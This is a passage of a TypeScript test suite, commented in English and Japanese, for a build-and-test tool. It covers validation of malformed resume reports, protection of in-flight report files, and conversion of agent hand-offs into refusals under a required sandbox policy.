          toolchain: 'npm',
          test: [],
          build: [null],
          timedOut: [],
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          testScope: 'not an object',
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          testScope: { workspaces: 'not a list' },
        }),
        // Element shapes, not only the lists: notRun entries become shell
        // commands, so a [null] that cleared an arrays-only check crashed in
        // the escaper instead of refusing here.
        //
        // 日本語
        // リストだけでなく要素の形も: notRun のエントリはシェルコマンドになるので、配列だけのチェックを通過した
        // [null] は、ここで拒否されずにエスケープ処理の中でクラッシュしていた。
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          testScope: { workspaces: ['packages/core'], notRun: [null] },
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          testScope: { workspaces: [42] },
        }),
        // Element CONTENT, not only type: '' workspaces resolve npm to the
        // root suite — a different measurement wearing the requested one's
        // name — and a null in timedOut crashes the merge's filter.
        //
        // 日本語
        // 型だけでなく要素の「中身」も: '' のワークスペースは npm をルートのスイートに解決させる — 要求されたものの
        // 名前を名乗る別の測定だ — そして timedOut 中の null はマージのフィルタをクラッシュさせる。
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [null],
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          testScope: { workspaces: [''] },
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [{ command: '' }],
          build: [],
          timedOut: [],
        }),
        // The identity's own shapes: `tree: null` slipped past a
        // presence-only check and crashed on `null.ino` INSIDE the gate that
        // exists to refuse with a named fix.
        //
        // 日本語
        // 同一性自身の形: `tree: null` は存在だけのチェックをすり抜け、名前付きの修正方法で拒否するために存在する
        // ゲートの「中で」`null.ino` によりクラッシュしていた。
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          run: { root: '/x', tree: null },
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          run: { root: '/x', tree: { ino: 'not a number', birth: 1 } },
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          run: { root: '' },
        }),
        // The fields the continuation walks beyond the arrays: a non-iterable
        // `affected` crashed the ordering seed, a string `notBuilt` crashed
        // the refusal's join — and `notBuilt: true`, worst of all, SKIPPED
        // the unbuilt-tree refusal silently and ran suites against packages
        // never compiled.
        //
        // 日本語
        // 継続が配列以外に走査するフィールド: 反復不可能な `affected` は順序付けの種でクラッシュし、文字列の
        // `notBuilt` は拒否メッセージの join でクラッシュした — そして最悪なのは `notBuilt: true` で、未ビルドの
        // ツリーに対する拒否を黙ってスキップし、一度もコンパイルされていないパッケージに対してスイートを実行していた。
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          affected: {},
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          affected: ['packages/core'],
          notBuilt: 'packages/core',
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          affected: ['packages/core'],
          notBuilt: true,
        }),
        JSON.stringify({
          toolchain: 'npm',
          test: [],
          build: [],
          timedOut: [],
          affected: ['packages/core'],
          testScope: { workspaces: ['packages/core'], caveat: 42 },
        }),
      ]) {
        writeFileSync(outPath, corrupt);
        expect(() =>
          runBuildTest({
            plan: planPath,
            worktree: root,
            out: outPath,
            timeout: 60,
            install: true,
            resume: true,
            exec: okResult,
          }),
        ).toThrow(/is not one\. Run build-test without --resume first/);
      }
    });

    it('refuses rather than OVERWRITING the report when no toolchain applies', () => {
      // The worst failure filed against this branch: the handler writes what
      // runBuildTest returns to --out, which for a resume is the file it just
      // read. A fresh unsupported report would replace an in-flight one, and
      // the chain stays dead after the worktree path is fixed.
      //
      // 日本語
      // このブランチに対して報告された最悪の失敗: ハンドラーは runBuildTest が返したものを --out に書き、再開の場合
      // それは今読んだばかりのファイルである。新規の unsupported レポートが進行中のものを置き換えてしまい、
      // ワークツリーのパスを直した後も連鎖は死んだままになる。
      const bare = mkdtempSync(join(tmpdir(), 'bt-bare-'));
      try {
        threePackages();
        const outPath = join(root, 'report.json');
        const inFlight = {
          toolchain: 'npm',
          run: runId(bare),
          affected: ['packages/core'],
          buildSet: ['packages/core'],
          widenedWith: [],
          install: okResult('npm ci --no-audit --no-fund'),
          build: [okResult('npm run build --workspace="packages/core"')],
          test: [okResult('npm test --workspace="packages/core"')],
          ok: true,
          timedOut: [],
          note: 'in flight',
          testScope: { workspaces: ['packages/core'], notRun: ['packages/a'] },
        };
        writeFileSync(outPath, JSON.stringify(inFlight));

        expect(() =>
          runBuildTest({
            plan: planPath,
            worktree: bare,
            out: outPath,
            timeout: 60,
            install: true,
            resume: true,
            exec: okResult,
          }),
        ).toThrow(/no supported toolchain applies/);
        // The refusal must leave the file exactly as it found it.
        // 拒否は、ファイルを見つけたときのままの状態で残さなければならない。
        expect(JSON.parse(readFileSync(outPath, 'utf8'))).toEqual(inFlight);
      } finally {
        rmSync(bare, { recursive: true, force: true });
      }
    });

    // 【補足】継続元のレポートが npm ツールチェーンでスコープしていなかった（unsupported）場合、何も実行せずその旨を述べること。
    it('says so when the report it continues scoped no npm toolchain', () => {
      threePackages();
      const outPath = join(root, 'report.json');
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'unsupported',
          run: runId(),
          affected: [],
          buildSet: [],
          widenedWith: [],
          install: null,
          build: [],
          test: [],
          ok: true,
          timedOut: [],
          note: 'no npm project here to scope',
        }),
      );
      const calls: string[] = [];
      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        out: outPath,
        timeout: 60,
        install: true,
        resume: true,
        exec: (command) => {
          calls.push(command);
          return okResult(command);
        },
      });
      expect(calls).toEqual([]);
      expect(rep.note).toContain('did not scope an npm');
    });

    // 【補足】継続元の実行がすでに完了していた場合、何も実行せず「再開するものは無い」と述べること。
    it('says so when the run it continues had already finished', () => {
      threePackages();
      const outPath = join(root, 'report.json');
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'npm',
          run: runId(),
          affected: ['packages/core'],
          buildSet: ['packages/core'],
          widenedWith: [],
          install: null,
          build: [],
          test: [okResult('npm test --workspace="packages/core"')],
          ok: true,
          timedOut: [],
          note: 'ran everything',
          testScope: { workspaces: ['packages/core'] },
        }),
      );
      const calls: string[] = [];
      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        out: outPath,
        timeout: 60,
        install: true,
        resume: true,
        exec: (command) => {
          calls.push(command);
          return okResult(command);
        },
      });
      expect(calls).toEqual([]);
      expect(rep.note).toContain('Nothing to resume');
    });
  });
});

// 【補足】applyHandOffPolicy(): どのアダプターもリポジトリをスコープできず「エージェント自身のシェルで
// インストール・ビルドしてほしい」という引き渡し（hand-off）レポートになったとき、サンドボックスポリシーが
// `required`（または `tiered`）ならそれを「拒否（refused）」レポートに変換する関数。エージェントの
// シェルはサンドボックスで隔離できないため、ポリシーを守るには手作業での実行もさせてはならない。
describe('applyHandOffPolicy', () => {
  // 【補足】`'unsupported' as const` はリテラル型を保つ指定で、string に広がらず toolchain のユニオン型に適合する。
  const handOff = {
    toolchain: 'unsupported' as const,
    affected: [],
    buildSet: [],
    widenedWith: [],
    install: null,
    build: [],
    test: [],
    timedOut: [],
    ok: true,
    note: 'build-test could not scope this repo',
  };

  it('converts a hand-off to a refusal under `required`', () => {
    // The hand-off tells the agent to install and build with its own shell,
    // which nothing here contains. This conversion has been wrong twice — once
    // as a precondition that was never true, once as a wrapper on two of the
    // three routes that produce it — so what it produces is pinned here rather
    // than left to the call site.
    //
    // 日本語
    // 引き渡しはエージェントに自分のシェルでインストール・ビルドするよう伝えるが、ここではそれを封じ込めるものが
    // 何も無い。この変換は 2 度誤っていた — 一度は決して成り立たない前提条件として、一度はそれを生む 3 経路のうち
    // 2 つにしか掛からないラッパーとして — なので、それが生成するものを呼び出し側任せにせずここで固定する。
    const got = applyHandOffPolicy(handOff, 'required');
    expect(got.toolchain).toBe('refused');
    // NOT `ok`, or a reader treats it as a clean hand-off and does by hand
    // exactly what the policy refused.
    //
    // 日本語
    // `ok` では「ない」。さもないと読み手はそれをきれいな引き渡しとして扱い、ポリシーが拒否したことを
    // まさに手作業で行ってしまう。
    expect(got.ok).toBe(false);
    expect(got.note).toContain('do not run the commands by hand');
    expect(got.build).toEqual([]);
    expect(got.test).toEqual([]);
  });

  // 【補足】`off` と `auto` のポリシーでは引き渡しレポートを変換せず、同じオブジェクトをそのまま返すこと。
  it('leaves a hand-off alone under the other policies', () => {
    for (const policy of ['off', 'auto'] as const) {
      expect(applyHandOffPolicy(handOff, policy)).toBe(handOff);
    }
  });

  it('refuses to convert on a --resume, which would destroy the report', () => {
    // The invariant the other two continuation exits enforce with a throw:
    // "a continuation must never answer with a FRESH report". This conversion
    // was added after both and returns one — which the handler writes over the
    // report the call was asked to continue, and that refusal carries no run
    // identity, so every later resume fails the identity check. A policy
    // tightened between the first call and the resume is enough to trigger it,
    // on the unscopeable repo shapes that reach a hand-off in the first place.
    //
    // 日本語
    // 他の 2 つの継続の出口が throw で強制している不変条件:「継続は決して新規のレポートで答えてはならない」。
    // この変換は両者の後に追加され、新規のレポートを返す — ハンドラーはそれを継続を依頼されたレポートの上に書き、
    // その拒否は実行の同一性を持たないので、その後のすべての再開が同一性チェックで失敗する。最初の呼び出しと
    // 再開の間にポリシーが厳しくなるだけでこれが起き得る。そもそも引き渡しに至る、スコープ不能なリポジトリの形で。
    // 【補足】resumeWouldDestroyReport() は runBuildTest() 内でこの状況を検出して throw するための述語。
    expect(resumeWouldDestroyReport(handOff, true, 'required')).toBe(true);
    // A fresh call converts normally — that is the whole point of the
    // conversion.
    //
    // 日本語
    // 新規の呼び出しは通常どおり変換する — それこそがこの変換の目的である。
    expect(resumeWouldDestroyReport(handOff, false, 'required')).toBe(false);
    // And a resume of a real run is never touched.
    // そして実際の実行の再開には決して手を触れない。
    expect(
      resumeWouldDestroyReport(
        { ...handOff, toolchain: 'npm' },
        true,
        'required',
      ),
    ).toBe(false);
  });

  // 【補足】実際に npm でスコープした実行（toolchain: 'npm'）は `required` でも変換しないこと。
  it('never converts a real run', () => {
    const real = { ...handOff, toolchain: 'npm' as const };
    expect(applyHandOffPolicy(real, 'required')).toBe(real);
  });
});
